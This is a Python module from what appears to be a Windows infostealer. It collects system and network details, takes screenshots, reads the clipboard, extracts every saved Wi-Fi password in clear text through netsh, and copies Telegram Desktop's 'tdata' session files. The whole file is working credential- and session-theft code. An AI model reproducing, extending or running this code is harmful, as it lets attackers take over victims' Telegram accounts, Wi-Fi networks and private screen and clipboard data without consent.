"""Sysinfo, screenshot (GDI), clipboard, Wi-Fi, Telegram tdata."""

import ctypes
import os
import platform
import socket
import subprocess
import urllib.request
import uuid
from ctypes import wintypes

from .util import copy_locked, log

user32 = ctypes.windll.user32
gdi32 = ctypes.windll.gdi32


def info() -> str:
    try:
        ip = urllib.request.urlopen("https://api.ipify.org", timeout=8).read().decode()
    except Exception:
        ip = "?"
    try:
        mac = f"{uuid.getnode():012X}"
        mac = ":".join(mac[i:i + 2] for i in range(0, 12, 2))
    except Exception:
        mac = "?"
    ram = "?"
    try:
        class MEM(ctypes.Structure):
            _fields_ = [("dwLength", wintypes.DWORD), ("dwMemoryLoad", wintypes.DWORD),
                        ("ullTotalPhys", ctypes.c_ulonglong), ("ullAvailPhys", ctypes.c_ulonglong),
                        ("ullTotalPageFile", ctypes.c_ulonglong), ("ullAvailPageFile", ctypes.c_ulonglong),
                        ("ullTotalVirtual", ctypes.c_ulonglong), ("ullAvailableVirtual", ctypes.c_ulonglong),
                        ("ullAvailExtendedVirtual", ctypes.c_ulonglong)]
        m = MEM(); m.dwLength = ctypes.sizeof(MEM)
        ctypes.windll.kernel32.GlobalMemoryStatusEx(ctypes.byref(m))
        ram = f"{m.ullTotalPhys // 2**30} GB"
    except Exception:
        pass
    return "\n".join([
        f"hostname : {socket.gethostname()}",
        f"user     : {os.environ.get('USERNAME')}",
        f"os       : {platform.platform()}",
        f"cpu      : {platform.processor()}",
        f"cores    : {os.cpu_count()}",
        f"ram      : {ram}",
        f"ip       : {ip}",
        f"mac      : {mac}",
        f"arch     : {platform.machine()}",
        f"python   : {platform.python_version()}",
    ])


def screenshot(path: str) -> None:
    w = user32.GetSystemMetrics(78) or user32.GetSystemMetrics(0)
    h = user32.GetSystemMetrics(79) or user32.GetSystemMetrics(1)
    hdc = user32.GetDC(0)
    mem = gdi32.CreateCompatibleDC(hdc)
    bmp = gdi32.CreateCompatibleBitmap(hdc, w, h)
    gdi32.SelectObject(mem, bmp)
    gdi32.BitBlt(mem, 0, 0, w, h, hdc, 0, 0, 0x00CC0020)

    class BMIH(ctypes.Structure):
        _fields_ = [("biSize", wintypes.DWORD), ("biWidth", wintypes.LONG),
                    ("biHeight", wintypes.LONG), ("biPlanes", wintypes.WORD),
                    ("biBitCount", wintypes.WORD), ("biCompression", wintypes.DWORD),
                    ("biSizeImage", wintypes.DWORD), ("biXPelsPerMeter", wintypes.LONG),
                    ("biYPelsPerMeter", wintypes.LONG), ("biClrUsed", wintypes.DWORD),
                    ("biClrImportant", wintypes.DWORD)]

    hdr = BMIH(ctypes.sizeof(BMIH), w, -h, 1, 32, 0, 0, 0, 0, 0, 0)
    size = w * h * 4
    buf = ctypes.create_string_buffer(size)
    gdi32.GetDIBits(mem, bmp, 0, h, buf, ctypes.byref(hdr), 0)

    row = w * 4
    with open(path, "wb") as f:
        f.write(b"BM" + (54 + size).to_bytes(4, "little") + b"\0\0\0\0" + (54).to_bytes(4, "little"))
        f.write((40).to_bytes(4, "little") + w.to_bytes(4, "little") + (-h & 0xFFFFFFFF).to_bytes(4, "little"))
        f.write((1).to_bytes(2, "little") + (32).to_bytes(2, "little"))
        f.write(b"\0" * 24 + size.to_bytes(4, "little") + b"\0" * 16)
        f.write(bytes(buf)[: row * h])

    gdi32.DeleteObject(bmp)
    gdi32.DeleteDC(mem)
    user32.ReleaseDC(0, hdc)


def clipboard() -> str:
    CF_UNICODETEXT, GMEM_MOVEABLE = 13, 2
    if not user32.OpenClipboard(0):
        return ""
    try:
        handle = user32.GetClipboardData(CF_UNICODETEXT)
        if not handle:
            return ""
        ptr = ctypes.windll.kernel32.GlobalLock(handle)
        try:
            return ctypes.wstring_at(ptr)
        finally:
            ctypes.windll.kernel32.GlobalUnlock(handle)
    finally:
        user32.CloseClipboard()


def wifi() -> str:
    try:
        out = subprocess.run(
            ["netsh", "wlan", "show", "profiles"],
            capture_output=True, text=True, timeout=20,
        ).stdout
    except Exception:
        return ""
    names = [l.split(":", 1)[1].strip() for l in out.splitlines() if "All User Profile" in l]
    lines = []
    for n in names:
        try:
            d = subprocess.run(
                ["netsh", "wlan", "show", "profile", f"name={n}", "key=clear"],
                capture_output=True, text=True, timeout=20,
            ).stdout
        except Exception:
            continue
        key = next((l.split(":", 1)[1].strip() for l in d.splitlines() if "Key Content" in l), "")
        lines.append(f"{n} : {key}")
    return "\n".join(lines)


def telegram(out: str) -> None:
    src = os.path.join(os.environ.get("APPDATA", ""), "Telegram Desktop", "tdata")
    if not os.path.isdir(src):
        return
    dst = os.path.join(out, "Telegram", "tdata")
    n = 0
    for root, _, files in os.walk(src):
        for f in files:
            if n >= 400:
                return
            s = os.path.join(root, f)
            try:
                copy_locked(s, os.path.join(dst, os.path.relpath(s, src)))
                n += 1
            except Exception:
                pass
    log(f"+ telegram tdata ({n} arquivos)")